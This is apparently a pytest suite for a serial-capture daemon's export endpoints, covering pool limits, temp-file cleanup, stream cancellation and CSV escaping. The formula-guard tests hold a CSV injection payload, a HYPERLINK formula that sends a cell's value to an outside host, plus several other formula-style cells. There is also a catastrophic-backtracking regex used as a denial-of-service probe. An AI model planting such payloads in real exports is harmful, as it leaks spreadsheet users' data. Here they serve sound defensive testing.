"""Streamed and built exports (SPEC 3.4): the session-export pool and its refusal, the temp
copies' lifetime, a first-page refusal as a real status, the CSV formula guard on `raw`, and
closing a stream's source when the client leaves."""

from __future__ import annotations

import asyncio
import concurrent.futures
import contextlib
import io
import json
import os
import socket
import sqlite3
import threading
import time
import zipfile
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient

from mcuscope import server
from mcuscope import server as server_mod
from mcuscope.config import Config, ServerConfig, StorageConfig, resolve_db_path
from mcuscope.server import EXPORT_QUEUE_MAX, EXPORT_WORKERS, create_app
from mcuscope.store import Store
from tests.support import Stack, on_loop, stack_client
from tests.test_e2e import poll
from tests.test_export_lines_can import T0, _add
from tests.test_session_bundle import hold_temp_file_body

HOSTILE = "a" * 60 + "!"          # catastrophic for (a|aa)+$
HOSTILE_PATTERN = "(a|aa)+$"


def _app(tmp_path):
    config = Config(
        server=ServerConfig(host="127.0.0.1", port=0),
        storage=StorageConfig(db_path=str(tmp_path / "cap.db")),
    )
    return create_app(config, config_path=tmp_path / "config.toml")


def _client(app) -> TestClient:
    return TestClient(app, base_url="http://127.0.0.1", client=("127.0.0.1", 50000))


def _temp_copies(tmp_path) -> list[str]:
    return sorted(n for n in os.listdir(tmp_path) if n.startswith("mcuscope-"))


class _BlockedBuild:
    """Stands in for Store.export_session_db: parks every build until released."""

    def __init__(self) -> None:
        self.release = threading.Event()
        self.entered = threading.Semaphore(0)
        self.threads: list[str] = []
        self.paths: list[str] = []

    def __call__(self, store, dest_path, **_kw) -> int:
        self.threads.append(threading.current_thread().name)
        self.paths.append(dest_path)
        self.entered.release()
        assert self.release.wait(20), "the test never released the build"
        return 0

    def wait_entered(self, n: int = 1) -> None:
        for _ in range(n):
            assert self.entered.acquire(timeout=10), "a build never started"


@pytest.fixture
def blocked(monkeypatch):
    fake = _BlockedBuild()
    monkeypatch.setattr(Store, "export_session_db",
                        lambda self, dest_path, **kw: fake(self, dest_path, **kw))
    yield fake
    fake.release.set()   # never leave a pool worker parked for the next test


def _session_id(c: TestClient) -> int:
    return c.get("/status").json()["session"]["id"]


# -- API-1: a pool of its own, and a refusal past its queue ----------------------------------


def test_exports_past_the_queue_are_refused_and_builds_run_off_the_default_pool(
    tmp_path, blocked
) -> None:
    admitted = EXPORT_WORKERS + EXPORT_QUEUE_MAX
    with _client(_app(tmp_path)) as c:
        sid = _session_id(c)
        results: list[int] = []
        threads = [
            threading.Thread(target=lambda: results.append(
                c.get(f"/sessions/{sid}/export").status_code))
            for _ in range(admitted)
        ]
        for t in threads:
            t.start()
        blocked.wait_entered(EXPORT_WORKERS)
        assert poll(lambda: c.app.state.export_builds == admitted, 5)
        refused = c.get(f"/sessions/{sid}/export")
        assert refused.status_code == 503
        assert refused.json()["error"] == "too many session exports in progress; try again shortly"
        blocked.release.set()
        for t in threads:
            t.join(10)
        assert results == [200] * admitted
        assert poll(lambda: c.app.state.export_builds == 0, 5), "a finished build kept its slot"
        assert c.get(f"/sessions/{sid}/export").status_code == 200
    assert blocked.threads and all(n.startswith("mcu-export") for n in blocked.threads)


# -- LIFECYCLE-2: temp copies never outlive the daemon's interest in them --------------------


def test_a_temp_copy_is_named_for_its_capture_and_gone_after_download(tmp_path, blocked) -> None:
    with _client(_app(tmp_path)) as c:
        key = c.app.state.export_key
        blocked.release.set()
        assert c.get(f"/sessions/{_session_id(c)}/export").status_code == 200
        name = os.path.basename(blocked.paths[0])
        assert name.startswith(f"mcuscope-session-{key}-") and name.endswith(".db")
        assert _temp_copies(tmp_path) == [] and c.app.state.export_files == set()


def test_a_cancelled_export_removes_its_copy_when_the_build_returns(tmp_path, blocked) -> None:
    with _client(_app(tmp_path)) as c:
        sid = _session_id(c)

        async def cancel_mid_build() -> None:
            transport = httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1))
            async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1") as ac:
                task = asyncio.ensure_future(ac.get(f"/sessions/{sid}/export"))
                await asyncio.to_thread(blocked.wait_entered)
                task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await task

        on_loop(c, cancel_mid_build())
        assert os.path.exists(blocked.paths[0]), "positive control: the build made its copy"
        assert c.app.state.export_builds == 1, "a build still running must keep its slot"
        blocked.release.set()
        assert poll(lambda: not os.path.exists(blocked.paths[0]), 5), "the orphan stayed"
        assert poll(lambda: c.app.state.export_builds == 0, 5)
        assert c.app.state.export_files == set()


def test_a_stop_during_a_build_removes_its_copy(tmp_path, blocked) -> None:
    with _client(_app(tmp_path)) as c:
        sid = _session_id(c)
        ac = httpx.AsyncClient(
            transport=httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1)),
            base_url="http://127.0.0.1",
        )
        asyncio.run_coroutine_threadsafe(
            ac.get(f"/sessions/{sid}/export"), c.app.state.ports._loop
        )
        blocked.wait_entered()
        path = blocked.paths[0]
        assert os.path.exists(path)
    # The lifespan has run its finaliser; the build itself is still parked.
    assert not os.path.exists(path), "the stop left the in-flight copy behind"


@pytest.mark.parametrize("order", ["abandoned first", "finished first"])
def test_an_abandoned_job_removes_its_files_whichever_side_ends_last(tmp_path, order) -> None:
    live: set[str] = set()
    job = server_mod._ExportJob(live, str(tmp_path / "cap.db"), "k")
    made: list[str] = []

    def build(j) -> str:
        made.append(j.mkstemp("session", ".db"))
        if order == "abandoned first":
            job.abandon()
        return made[0]

    assert job.run(build) == made[0]
    if order == "finished first":
        assert os.path.exists(made[0]), "positive control: a finished build keeps its file"
        job.abandon()
    # A finished job's removal runs on the one-worker cleanup pool: wait for it in order.
    server_mod._pool("export-cleanup", 1).submit(lambda: None).result(timeout=10)
    assert not os.path.exists(made[0]) and live == set()


class _ProgressHook:
    """Takes the progress handler `_ExportJob.on_open` installs: a connection holds one
    handler, so the crawl below must call it rather than replace it."""

    handler = None

    def set_progress_handler(self, handler, _n) -> None:
        self.handler = handler


class _SlowCopy:
    """Wraps the real Store.export_session_db: its copy crawls (a progress handler sleeps),
    and how the copy ended is recorded, so an interrupt is told apart from a completion."""

    def __init__(self) -> None:
        self.started = threading.Event()
        self.outcome: list[str] = []
        self.paths: list[str] = []
        self.real = Store.export_session_db

    def __call__(self, store, dest_path, **kw):
        self.paths.append(dest_path)
        hook = kw.pop("on_open", None)

        def on_open(conn) -> None:
            job = _ProgressHook()
            if hook is not None:
                hook(job)

            def crawl() -> int:
                if conn.in_transaction:   # the INSERTs, not the schema or the ATTACH
                    # Under way once a page is written: a file removed before that fails the
                    # write itself, whatever stops the copy.
                    if os.path.exists(dest_path + "-journal"):
                        self.started.set()
                    time.sleep(0.05)
                return job.handler() if job.handler is not None else 0

            conn.set_progress_handler(crawl, 100)

        try:
            n = self.real(store, dest_path, on_open=on_open, **kw)
        except BaseException as exc:
            self.outcome.append(f"raised {exc}")
            raise
        self.outcome.append(f"copied {n}")
        return n


def _seed(c: TestClient, n: int) -> None:
    store = c.app.state.store

    async def many() -> None:
        await asyncio.gather(*(
            store.add_line(ts=time.time(), port="board", dir="rx", chan="debug", seq=None,
                           raw=f"row {i}") for i in range(n)))

    on_loop(c, many(), timeout=60)


@pytest.fixture
def slow(monkeypatch):
    fake = _SlowCopy()
    monkeypatch.setattr(Store, "export_session_db",
                        lambda self, dest_path, **kw: fake(self, dest_path, **kw))
    return fake


def test_a_cancelled_export_interrupts_its_copy(tmp_path, slow) -> None:
    with _client(_app(tmp_path)) as c:
        _seed(c, 3000)
        sid = _session_id(c)

        async def cancel_mid_copy() -> None:
            transport = httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1))
            async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1") as ac:
                task = asyncio.ensure_future(ac.get(f"/sessions/{sid}/export"))
                assert await asyncio.to_thread(slow.started.wait, 10), "the copy never ran"
                task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await task

        on_loop(c, cancel_mid_copy(), timeout=20)
        assert poll(lambda: bool(slow.outcome), 10), "the copy was not stopped"
        assert "interrupted" in slow.outcome[0], slow.outcome   # stopped, not finished
        assert poll(lambda: not os.path.exists(slow.paths[0]), 5)
        assert _temp_copies(tmp_path) == []


def test_a_stop_interrupts_a_copy_in_flight(tmp_path, slow) -> None:
    with _client(_app(tmp_path)) as c:
        _seed(c, 3000)
        ac = httpx.AsyncClient(
            transport=httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1)),
            base_url="http://127.0.0.1",
        )
        fut = asyncio.run_coroutine_threadsafe(
            ac.get(f"/sessions/{_session_id(c)}/bundle"), c.app.state.ports._loop
        )
        if not slow.started.wait(30):   # a hang guard: say what the request did instead
            answer = (fut.exception() or fut.result()) if fut.done() else "still pending"
            pytest.fail(f"the copy never ran: {answer!r}")
    assert poll(lambda: bool(slow.outcome), 10), "the stop left the copy running"
    assert "interrupted" in slow.outcome[0], slow.outcome   # stopped, not finished
    assert _temp_copies(tmp_path) == []


def test_a_build_and_its_waiter_answer_503_at_a_stop(tmp_path, slow, monkeypatch) -> None:
    """The stop ends them at once: left to the graceful wait, each held it for its whole length
    and was then cancelled into a 500."""
    monkeypatch.setattr(server, "EXPORT_WORKERS", 1)
    monkeypatch.setattr(server, "EXPORT_QUEUE_MAX", 0)
    monkeypatch.setattr(server, "_pools", {})   # kept per process: not one of a single worker
    with _client(_app(tmp_path)) as c:
        _seed(c, 3000)
        url = f"/sessions/{_session_id(c)}/bundle"
        ac = httpx.AsyncClient(
            transport=httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1)),
            base_url="http://127.0.0.1",
        )
        loop, state = c.app.state.ports._loop, c.app.state
        built = asyncio.run_coroutine_threadsafe(ac.get(url), loop)
        assert slow.started.wait(30)
        waiting = asyncio.run_coroutine_threadsafe(ac.get(f"{url}?wait=1"), loop)
        assert poll(lambda: state.export_waiters == 1, 10)
        loop.call_soon_threadsafe(state.store.stop_subscribers)
        for fut in (built, waiting):
            r = fut.result(20)
            assert r.status_code == 503, r.text
            assert r.json()["error"] == "daemon is shutting down; the read was cut short"
        assert poll(lambda: bool(slow.outcome), 10), "the stop left the copy running"
        assert "interrupted" in slow.outcome[0], slow.outcome


def test_a_bundle_cut_while_it_is_prepared_answers_503(tmp_path, monkeypatch) -> None:
    """Its reads run before the build does, and a cut there was a 400 like a bad request."""
    reading = threading.Event()

    def endless(*, conn, **_kwargs):
        reading.set()
        conn.execute("WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n LIMIT "
                     "300000000) SELECT COUNT(*) FROM n").fetchone()

    with _client(_app(tmp_path)) as c:
        _seed(c, 10)
        store = c.app.state.store
        monkeypatch.setattr(store, "plot_streams_safe", lambda **kw: store._offload(endless, **kw))
        url = f"/sessions/{_session_id(c)}/bundle"
        with concurrent.futures.ThreadPoolExecutor(1) as pool:
            fut = pool.submit(c.get, url)
            assert reading.wait(30)
            c.app.state.ports._loop.call_soon_threadsafe(store.stop_subscribers)
            r = fut.result(20)
        assert r.status_code == 503, r.text
        assert r.json()["error"] == "daemon is shutting down; the read was cut short"
        assert c.app.state.export_builds == 0


def test_an_abandon_between_open_and_the_first_statement_stops_the_copy(tmp_path) -> None:
    """The copy has its connection but has run no SQL when the abandon lands: an
    interrupt() then was lost, and the copy ran to the end."""
    import sqlite3

    with _client(_app(tmp_path)) as c:
        _seed(c, 3000)
        store = c.app.state.store
        session = {"id": 1, "name": "n", "note": "", "started_ts": 0.0, "ended_ts": None,
                   "start_id": 1, "end_id": None, "auto": 0}
        job = server_mod._ExportJob(set(), str(tmp_path / "cap.db"), "k")

        def on_open(conn) -> None:
            job.on_open(conn)
            job.abandon()

        def build(j: server_mod._ExportJob) -> str:
            path = j.mkstemp("session", ".db")
            copied.append(store.export_session_db(
                path, id_from=session["start_id"], id_to=None, session=session,
                on_open=on_open))
            return path

        copied: list[int] = []
        with pytest.raises(sqlite3.OperationalError, match="interrupted"):
            job.run(build)
        assert copied == [] and _temp_copies(tmp_path) == []


def test_an_export_opened_after_its_abandon_never_starts(tmp_path) -> None:
    import sqlite3

    job = server_mod._ExportJob(set(), str(tmp_path / "cap.db"), "k")
    job.on_open(sqlite3.connect(":memory:"))                  # positive control: accepted
    job.abandon()
    with pytest.raises(server_mod._ExportAbandoned):
        job.on_open(sqlite3.connect(":memory:"))


def test_a_cancelled_bundle_stops_while_writing_a_member(tmp_path, monkeypatch) -> None:
    # Before its first member the build copies the session into a fresh SQLite file (19
    # schema statements, each its own journalled transaction) and deflates that copy into
    # the zip; it may also queue in the process-wide export pool. On a loaded Windows runner
    # that ran past the 10 s this test used to allow, and the cancel never got to race a
    # member (class 21). So the test waits for the member itself, or for the request to end
    # without one, and has no deadline on that wait.
    stages: list[str] = []
    real_copy = Store.export_session_db

    def copy(self, *args, **kwargs):
        stages.append("copying capture.db")
        n = real_copy(self, *args, **kwargs)
        stages.append("copied capture.db")
        return n

    monkeypatch.setattr(Store, "export_session_db", copy)
    with _client(_app(tmp_path)) as c:
        sid = _session_id(c)
        loop = c.app.state.ports._loop
        member: asyncio.Future = loop.create_future()

        def endless():
            loop.call_soon_threadsafe(lambda: member.done() or member.set_result(None))
            while True:
                yield {"id": 1, "ts": 1.0, "port": "board", "dir": "rx", "chan": "debug",
                       "seq": None, "raw": "x" * 200}

        async def lines_export(self, **_kw):
            return endless()

        monkeypatch.setattr(Store, "open_lines_export", lines_export)

        async def cancel_mid_member() -> None:
            transport = httpx.ASGITransport(app=c.app, client=("127.0.0.1", 1))
            async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1") as ac:
                task = asyncio.ensure_future(ac.get(f"/sessions/{sid}/bundle"))
                await asyncio.wait((member, task), return_when=asyncio.FIRST_COMPLETED)
                if not member.done():
                    r = task.result()
                    raise AssertionError(
                        f"the bundle answered before any member was written: "
                        f"{r.status_code} {r.text[:200]} (stages {stages})"
                    )
                assert not task.done(), "positive control: the build is mid-member"
                task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await task

        # A hang guard only, inside pytest-timeout's 90 s backstop so its message survives:
        # a passing run never waits on it, and the race above has no deadline. `stages`
        # says how far a stuck build got.
        try:
            on_loop(c, cancel_mid_member(), timeout=60)
        except concurrent.futures.TimeoutError as exc:   # not the builtin on 3.10
            raise AssertionError(f"the build never reached a member (stages {stages})") from exc
        # The build's own failure path removes its files, so they only go once it stops.
        assert poll(lambda: _temp_copies(tmp_path) == [], 10), "the abandoned bundle kept going"
        assert poll(lambda: c.app.state.export_builds == 0, 5)


def test_startup_sweeps_only_this_captures_leftovers(tmp_path) -> None:
    key = server_mod._export_key(str(tmp_path / "cap.db"))
    mine = [f"mcuscope-session-{key}-ab_c1234.db", f"mcuscope-session-{key}-ab_c1234.db-journal",
            f"mcuscope-bundle-{key}-zz9x0aaa.zip", f"mcuscope-bundle-{key}-zz9x0aab.db"]
    theirs = [f"mcuscope-session-{'0' * 8}-ab_c1234.db", "mcuscope-session-abcd1234.db",
              f"mcuscope-session-{key}-ab-c.db", "notes.txt"]
    for name in mine + theirs:
        (tmp_path / name).write_text("x")
    with _client(_app(tmp_path)):
        pass
    left = set(os.listdir(tmp_path))
    assert not left & set(mine), f"own leftovers survived: {left & set(mine)}"
    assert set(theirs) <= left, "the sweep touched a file that is not this capture's"


# -- API-3: a first-page refusal is a status, not a cut stream --------------------------------


def test_a_regex_that_trips_on_the_first_page_is_a_400(tmp_path) -> None:
    with _client(_app(tmp_path)) as c:
        c.post("/marker", json={"text": HOSTILE})
        ok = c.get("/lines/export", params={"match": "a+!", "format": "jsonl"})
        assert ok.status_code == 200 and HOSTILE in ok.text           # positive control
        r = c.get("/lines/export", params={"match": HOSTILE_PATTERN, "format": "csv"})
        assert r.status_code == 400, r.text
        assert "match pattern" in r.json()["error"]


# -- API-10: the CSV raw cell is guarded, jsonl stays faithful ------------------------------


def test_the_csv_raw_cell_is_formula_guarded_and_jsonl_is_faithful(tmp_path) -> None:
    payload = '=HYPERLINK("http://x/?"&A1,"ok")'
    with _client(_app(tmp_path)) as c:
        c.post("/marker", json={"text": payload})
        csv_text = c.get("/lines/export", params={"format": "csv", "chan": "marker"}).text
        row = csv_text.strip().splitlines()[-1]
        assert row.endswith(',"\'=HYPERLINK(""http://x/?""&A1,""ok"")"'), row
        assert ",-," in row, "dir `-` is daemon vocabulary and stays unguarded"
        jsonl = c.get("/lines/export", params={"format": "jsonl", "chan": "marker"}).text
        assert json.loads(jsonl.strip().splitlines()[-1])["raw"] == payload


# -- PERF-2: a stream's source is closed when the client leaves ------------------------------


STREAMS = {
    "/plot/export?names=v": ("iter_plot_export", {
        "line_id": 1, "ts": 1.0, "port": "board", "tick_ms": 1, "sid": None, "name": "v",
        "value": 1.0}),
    "/lines/export?format=csv": ("iter_lines_export", {
        "id": 1, "ts": 1.0, "port": "board", "dir": "rx", "chan": "debug", "seq": None,
        "raw": "x" * 200}),
    "/can/frames?format=csv": ("iter_can_export", {
        "line_id": 1, "ts": 1.0, "tick_ms": 1, "bus": 1, "can_id": 256, "ext": 0, "rtr": 0,
        "dlc": 2, "data_hex": "AABB"}),
}


@pytest.mark.parametrize("path", STREAMS)
def test_an_export_abandoned_after_its_headers_closes_its_source(stack: Stack, path) -> None:
    store = stack.app.state.store
    asyncio.run_coroutine_threadsafe(
        store.add_line(ts=time.time(), port="board", dir="rx", chan="event", seq=None,
                       raw="!p 1 v=1", plot=[(1, None, "v", 1.0)]),
        stack.app.state.ports._loop,
    ).result(5)
    attr, row = STREAMS[path]
    closed = threading.Event()
    started = threading.Event()

    def endless(**_kw):
        try:
            while True:
                started.set()
                yield row
        finally:
            closed.set()

    setattr(store, attr, endless)
    with socket.create_connection(("127.0.0.1", stack.http_port), timeout=5) as sock:
        sock.sendall(f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n".encode())
        assert sock.recv(4096).startswith(b"HTTP/1.1 200")   # what the UI's preflight reads
        assert started.wait(5)
    assert closed.wait(10), "the abandoned stream kept its source (and its read snapshot) open"


# -- D4: `raw` is faithful in every format ---------------------------------------------


HOSTILE_CELLS = ("-45.2 leading minus", "=SUM(A1)", "+1 and more", "@here", "\tstarts with a tab")


def test_csv_export_does_not_rewrite_a_captured_line(client) -> None:
    """Owner ruling 2026-09-23 (API-10): the csv `raw` cell carries the formula guard like
    the channel names; jsonl is the faithful format. The quoting and `dir` checks stand.
    """
    for raw in HOSTILE_CELLS:
        _add(client, ts=T0, raw=raw)
    body = client.get("/lines/export", params={"format": "csv", "chan": "debug"}).text
    cells = [line.split(",")[7] for line in body.splitlines()[1:]]
    unquoted = [c[1:-1].replace('""', '"') if c.startswith('"') else c for c in cells]
    assert unquoted == ["'" + raw for raw in HOSTILE_CELLS], body
    # And the quoting that keeps the file parseable is still there.
    _add(client, ts=T0, raw='has, a comma and "quotes"')
    last = client.get(
        "/lines/export", params={"format": "csv", "chan": "debug"}
    ).text.splitlines()[-1]
    assert last.endswith(',"has, a comma and ""quotes"""'), last
    # Same class, same fix: `dir` is `rx`, `tx` or `-`, and the guard was rewriting every
    # sys and marker row's `-` into `'-`, so the csv column disagreed with the JSON one.
    whole = client.get("/lines/export", params={"format": "csv"}).text
    dirs = {line.split(",")[4] for line in whole.splitlines()[1:]}
    assert dirs <= {"rx", "tx", "-"}, dirs


def test_a_channel_name_is_still_guarded(client) -> None:
    """The exemption is for `raw` alone: a device-declared name still cannot execute."""
    from mcuscope.server import _csv_cell

    assert _csv_cell("=cmd(1)") == "'=cmd(1)"
    assert _csv_cell("=cmd(1)", formula_guard=False) == "=cmd(1)"


def test_export_filename_avoids_windows_reserved_device_names() -> None:
    """`CON.db` / `COM1.db` cannot be created on Windows even with the extension."""
    from mcuscope.server import _safe_download_stem

    for name in ("com1", "CON", "aux", "LPT9", "nul"):
        stem = _safe_download_stem(name)
        assert stem.split(".")[0].upper() not in {
            "CON", "PRN", "AUX", "NUL", *(f"COM{i}" for i in range(1, 10)),
            *(f"LPT{i}" for i in range(1, 10)),
        }
    # Trailing dots and spaces are silently stripped by Windows, so they must not be the
    # only thing left, and an ordinary name is untouched.
    assert _safe_download_stem("...") == "session"
    assert _safe_download_stem("") == "session"
    assert _safe_download_stem("run-42") == "run-42"


def db_dir(stack: Stack) -> Path:
    return Path(resolve_db_path(stack.app.state.config)).parent


def temp_exports(stack: Stack) -> list[Path]:
    return sorted(db_dir(stack).glob("mcuscope-session-*"))


def wait_no_temp_exports(stack: Stack, timeout: float = 5.0) -> list[Path]:
    # The unlink runs server-side after the last body byte, so the client can observe the
    # end of the download first. Poll rather than sleep, and return what is left.
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        left = temp_exports(stack)
        if not left:
            return left
        time.sleep(0.02)
    return temp_exports(stack)


# -- CD3: the session export's temp copy ------------------------------------------------


def test_session_export_builds_its_temp_copy_beside_the_capture(
    stack: Stack, monkeypatch
) -> None:
    gate = hold_temp_file_body(monkeypatch)
    with stack_client(stack) as c:
        sid = c.post("/sessions", json={"name": "tmp-loc"}).json()["session"]["id"]
        with c.stream("GET", f"/sessions/{sid}/export") as r:
            assert r.status_code == 200
            # Mid-stream: the copy exists, and it is on the capture's own filesystem.
            during = temp_exports(stack)
            gate.set()
            r.read()
    assert len(during) == 1
    assert wait_no_temp_exports(stack) == []


def test_session_export_leaves_no_temp_file_behind(stack: Stack) -> None:
    with stack_client(stack) as c:
        sid = c.post("/sessions", json={"name": "tmp-clean"}).json()["session"]["id"]
        r = c.get(f"/sessions/{sid}/export")
    assert r.status_code == 200 and r.content[:6] == b"SQLite"
    assert wait_no_temp_exports(stack) == []


def test_a_disconnected_download_still_removes_the_temp_copy(tmp_path) -> None:
    # A BackgroundTask runs only after the body is sent, so this was the leak: a send that
    # raises stands in for the client that closed the connection mid-download.
    tmp = tmp_path / "mcuscope-session-x.db"
    tmp.write_bytes(b"SQLite format 3\x00")
    resp = server._TempFileResponse(str(tmp), live=set(), media_type="application/vnd.sqlite3")
    scope = {"type": "http", "method": "GET", "headers": []}

    async def receive():
        return {"type": "http.disconnect"}

    async def send(message):
        raise ConnectionResetError("client went away")

    async def go():
        await resp(scope, receive, send)

    with pytest.raises(ConnectionResetError):
        asyncio.run(go())
    assert not tmp.exists()


def test_export_tmp_dir_for_a_memory_capture_is_the_system_temp() -> None:
    # Path(":memory:").parent is ".", the daemon's CWD, which for a detached daemon is
    # wherever the launcher was; an in-memory capture must fall back to the system temp.
    assert server._export_dir(":memory:") is None
    got = server._export_dir("relative.db")
    assert got == "."   # a relative capture really lives in the CWD, so that is correct


# -- the definitions in force as the session starts -----------------------------------


def _board_line(c: TestClient, raw: str, port: str = "a", plot=None) -> int:
    return on_loop(c, c.app.state.store.add_line(
        ts=time.time(), port=port, dir="rx", chan="event", seq=None, raw=raw, plot=plot))["id"]


def test_a_session_archive_decodes_from_its_first_sample(tmp_path, monkeypatch) -> None:
    """A definition declared before the session left the archive's samples undecoded until
    the next rebroadcast. Everything the archive says of the session is as in the capture."""
    monkeypatch.setattr(server_mod, "PLOT_DEF_LOOKBACK", 10)
    (tmp_path / "live").mkdir()
    (tmp_path / "copy").mkdir()

    def reads(c: TestClient) -> dict:
        scope = {"session": "run"}
        row = c.get("/sessions", params={"name": "run"}).json()["sessions"][0]
        verdict = c.post("/assert", json={**scope, "forbid": ["PANIC"]}).json()
        del verdict["elapsed_ms"]
        return {
            "csv": c.get("/plot/export", params={**scope, "decode": 1}).text,
            "wide": c.get("/plot/export", params={
                **scope, "decode": 1, "format": "wide", "names": "mode,on"}).text,
            "lines": c.get("/lines", params={**scope, "limit": 1000}).json()["lines"],
            "text": c.get("/lines/export", params={**scope, "format": "csv"}).text,
            "session": {k: row[k] for k in ("id", "lines", "trimmed", "start_id", "end_id")},
            "assert": verdict,
        }

    with _client(_app(tmp_path / "live")) as c:
        _board_line(c, "!pd 2 far:u1")                       # past the lookback
        for _ in range(9):
            _board_line(c, "!e filler")
        old = _board_line(c, "!pd 1 mode:u1:=0=OLD")
        _board_line(c, "!pd 1 gone:u1", port="b")           # no line in the session
        want = _board_line(c, "!pd 1 mode:u1:=0=IDLE,1=RUN io:u1:/on")
        _board_line(c, "!pd 1 mode:zz")                      # not a definition: hides nothing
        sid = c.post("/sessions", json={"name": "run"}).json()["session"]["id"]
        _board_line(c, "!ps 1 5 01,01", plot=[(5, "1", "mode", 1.0), (5, "1", "on", 1.0)])
        end = c.post("/sessions/stop").json()["session"]["end_id"]
        assert old < want < end
        live = reads(c)
        r = c.get(f"/sessions/{sid}/export")
        zf = zipfile.ZipFile(io.BytesIO(c.get(f"/sessions/{sid}/bundle").content))
    assert ",RUN," in live["csv"] and "io.on" in live["wide"], "the capture itself decodes"

    for i, blob in enumerate((r.content, zf.read("capture.db"))):
        db = tmp_path / "copy" / f"{i}.db"
        db.write_bytes(blob)
        conn = sqlite3.connect(db)
        try:
            ids = [x[0] for x in conn.execute("SELECT id FROM lines ORDER BY id")]
        finally:
            conn.close()
        assert ids[0] == want and ids[1] == live["session"]["start_id"], "one row, the newest"
        assert ids[-1] == end
        app = create_app(Config(server=ServerConfig(host="127.0.0.1", port=0),
                                storage=StorageConfig(db_path=str(db))),
                         config_path=tmp_path / "config.toml")
        with _client(app) as c:
            assert reads(c) == live
    assert len(zf.read("lines.txt").decode().splitlines()) == live["session"]["lines"]
